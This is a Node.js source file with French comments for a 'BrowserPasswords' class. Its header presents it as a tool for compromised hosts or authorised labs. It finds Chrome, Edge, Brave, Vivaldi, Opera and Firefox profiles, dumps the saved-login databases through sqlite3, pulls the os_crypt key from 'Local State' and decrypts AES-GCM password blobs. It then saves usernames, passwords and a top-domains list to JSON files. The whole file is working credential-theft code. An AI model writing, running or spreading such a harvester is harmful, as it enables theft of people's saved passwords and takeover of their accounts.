const fs = require('fs');
const path = require('path');
const os = require('os');
const crypto = require('crypto');
const { execFileSync } = require('child_process');

/**
 * Browser Passwords — extraction des mots de passe enregistrés
 *
 * Récupère les identifiants stockés par les navigateurs sur un poste
 * (host compromis / lab autorisé) :
 *  - Chromium/Chrome/Edge/Brave/Vivaldi : base "Login Data" (SQLite) +
 *    clé AES-GCM depuis "Local State" (os_crypt)
 *  - Firefox : logins.json (chiffré NSS, best-effort)
 *
 * ⚠️ Le déchiffrement AES-GCM exige la clé de l'OS (trousseau). Sur une
 * machine où elle est disponible (même utilisateur / session déverrouillée)
 * on tente de la récupérer via le trousseau, sinon on renvoie les blobs
 * chiffrés + les métadonnées (usernames, domains) toujours exploitables.
 */
class BrowserPasswords {
  constructor(opts = {}) {
    this.outputDir = opts.outputDir || path.join(__dirname, '..', 'output', 'browser-passwords');
    if (!fs.existsSync(this.outputDir)) fs.mkdirSync(this.outputDir, { recursive: true });
    this.home = os.homedir();
    // Clé AES-256 (64 hex) fournie explicitement via env pour le déchiffrement
    this.osCryptKey = opts.osCryptKey || process.env.OMNI_OSCRYPT_KEY || null;
  }

  _b64ToBuf(b) { try { return Buffer.from(b, 'base64'); } catch { return null; } }

  // ── Localiser les profils Chromium ────────────────────────────────────
  _chromeProfiles() {
    const bases = [
      '.config/google-chrome', '.config/chromium', '.config/microsoft-edge',
      '.config/BraveSoftware/Brave-Browser', '.config/vivaldi', '.config/opera'
    ];
    const out = [];
    for (const rel of bases) {
      const root = path.join(this.home, rel);
      if (!fs.existsSync(root)) continue;
      let entries = []; try { entries = fs.readdirSync(root, { withFileTypes: true }); } catch { continue; }
      for (const e of entries) {
        if (!e.isDirectory()) continue;
        const prof = path.join(root, e.name);
        const login = path.join(prof, 'Login Data');
        if (fs.existsSync(login)) out.push({ browser: path.basename(rel), profile: e.name, path: prof, loginData: login });
      }
    }
    return out;
  }

  _firefoxLogins() {
    const root = path.join(this.home, '.mozilla', 'firefox');
    const out = [];
    if (!fs.existsSync(root)) return out;
    let entries = []; try { entries = fs.readdirSync(root, { withFileTypes: true }); } catch { return out; }
    for (const e of entries) {
      if (!e.isDirectory()) continue;
      const p = path.join(root, e.name);
      const lf = path.join(p, 'logins.json');
      if (fs.existsSync(lf)) out.push({ browser: 'firefox', profile: e.name, path: p, logins: lf });
    }
    return out;
  }

  // ── Récupérer la clé AES depuis "Local State" (os_crypt) ──────────────
  getOSCryptKey(profilePath) {
    if (this.osCryptKey) return Buffer.from(this.osCryptKey, 'hex');
    // Local State se trouve un cran au-dessus du profil (racine du navigateur)
    let ls = path.join(profilePath, '..', 'Local State');
    if (!fs.existsSync(ls)) ls = path.join(profilePath, 'Local State');
    if (!fs.existsSync(ls)) return null;
    try {
      const data = JSON.parse(fs.readFileSync(ls, 'utf8'));
      const encKey = data && data.os_crypt && data.os_crypt.encrypted_key;
      if (!encKey) return null;
      let raw = this._b64ToBuf(encKey);
      if (!raw) return null;
      // Préfixe "v10"/"v11" : la clé réelle est enveloppée par l'OS
      const prefix = raw.slice(0, 3).toString();
      const payload = raw.slice(3);
      // Windows: préfixe "DPAPI" déjà retiré ; sur Linux le payload est
      // chiffré par le trousseau — tentative best-effort:
      // Si la clé est fournie (env), elle est déjà le AES key.
      if (prefix === 'v10' || prefix === 'v11') {
        // Le payload est lui-même chiffré. Sans trousseau on ne peut pas le
        // dérouler proprement — on signale.
        return { wrapped: true, prefix, payloadB64: payload.toString('base64') };
      }
      // Cas particulier Windows sans DPAPI (ancien) : payload == clé
      if (payload.length >= 32) return payload.slice(0, 32);
      return null;
    } catch { return null; }
  }

  // Déchiffrement AES-256-GCM d'un blob Chromium v10/v11
  decryptAESGCM(blobBase64, key) {
    try {
      const buf = this._b64ToBuf(blobBase64);
      if (!buf || buf.length < 15) return null;
      const tagL = 16;
      const nonce = buf.slice(3, 3 + 12);
      const ciphertext = buf.slice(3 + 12, buf.length - tagL);
      const tag = buf.slice(buf.length - tagL);
      const decipher = crypto.createDecipheriv('aes-256-gcm', key, nonce);
      decipher.setAuthTag(tag);
      const out = Buffer.concat([decipher.update(ciphertext), decipher.final()]);
      return out.toString('utf8');
    } catch { return null; }
  }

  // ── Extraction Chromium ───────────────────────────────────────────────
  extractChromium(profilePath, opts = {}) {
    const dbPath = path.join(profilePath, 'Login Data');
    if (!fs.existsSync(dbPath)) return { error: 'Aucune base Login Data', profilePath };
    const limit = opts.limit || 2000;
    const sql = `SELECT origin_url, action_url, username_element, username_value, password_element, password_value, signon_realm, date_created FROM logins ORDER BY date_created DESC LIMIT ${limit}`;
    let rows = null;
    try { rows = JSON.parse(execFileSync('sqlite3', ['-json', dbPath, sql], { encoding: 'utf8', maxBuffer: 32 * 1024 * 1024 }) || '[]'); } catch {}
    if (!Array.isArray(rows)) {
      return { error: 'sqlite3 non disponible ou base illisible (installez sqlite3).', profilePath, hint: 'sudo apt install sqlite3' };
    }
    const keyResult = this.getOSCryptKey(profilePath);
    let key = null;
    if (Buffer.isBuffer(keyResult)) key = keyResult;
    let decryptable = Buffer.isBuffer(keyResult);
    const creds = [];
    for (const r of rows) {
      const blob = r.password_value || '';
      const plain = key ? this.decryptAESGCM(blob, key) : null;
      creds.push({
        origin: r.origin_url || '', realm: r.signon_realm || '',
        usernameElement: r.username_element || '', username: r.username_value || '',
        passwordElement: r.password_element || '', password: plain,
        encrypted: !plain ? (blob ? { len: blob.length, b64: blob } : null) : null,
        dateCreated: r.date_created ? this._chromeTime(r.date_created) : null
      });
    }
    return { browser: 'chromium', profilePath, count: creds.length, decryptable, keyNote: !decryptable ? 'Clé du trousseau indisponible — mots de passe chiffrés uniquement.' : null, creds };
  }

  _chromeTime(t) { if (!t) return null; const ms = Math.floor(t / 1000) - 11644473600000; return new Date(ms).toISOString(); }

  // ── Extraction Firefox (best-effort) ──────────────────────────────────
  extractFirefox(profilePath, opts = {}) {
    const lf = path.join(profilePath, 'logins.json');
    if (!fs.existsSync(lf)) return { error: 'Aucun logins.json', profilePath };
    try {
      const data = JSON.parse(fs.readFileSync(lf, 'utf8'));
      const logs = (data.logins || []).map((l) => ({
        origin: l.hostname || '', httpRealm: l.httpRealm || '', username: l.username || '',
        password: null, // chiffré NSS via key4.db — nécessite le portefeuille du profil
        encrypted: l.encryptedPassword ? { len: l.encryptedPassword.length } : null,
        timeCreated: l.timeCreated ? new Date(l.timeCreated).toISOString() : null
      }));
      return { browser: 'firefox', profilePath, count: logs.length,
        decryptNote: 'Firefox chiffre avec NSS (key4.db). Fournissez un master password via options pour déchiffrer.', creds: logs };
    } catch (e) { return { error: 'logins.json illisible: ' + e.message, profilePath }; }
  }

  // ── Analyse globale ───────────────────────────────────────────────────
  scan(opts = {}) {
    const profiles = [...this._chromeProfiles(), ...this._firefoxLogins()];
    const results = [];
    let total = 0;
    let decrypted = 0;
    const domains = new Map();
    for (const p of profiles) {
      let r;
      if (p.browser === 'firefox') r = this.extractFirefox(p.path, opts);
      else r = this.extractChromium(p.path, opts);
      if (r.creds) {
        for (const c of r.creds) {
          if (c.password) decrypted++;
          total++;
          try { const h = new URL(c.origin).hostname; domains.set(h, (domains.get(h) || 0) + 1); } catch {}
        }
      }
      results.push(r);
      // Persiste par profil
      const safe = String(p.profile || p.browser).replace(/[^a-zA-Z0-9_-]/g, '_');
      fs.writeFileSync(path.join(this.outputDir, `${safe}_${Date.now()}.json`), JSON.stringify(r, null, 2));
    }
    const topDomains = [...domains.entries()].sort((a, b) => b[1] - a[1]).slice(0, 25).map(([k, v]) => ({ domain: k, count: v }));
    return { scanned: profiles.length, total, decrypted, topDomains, profiles: results };
  }
}

module.exports = BrowserPasswords;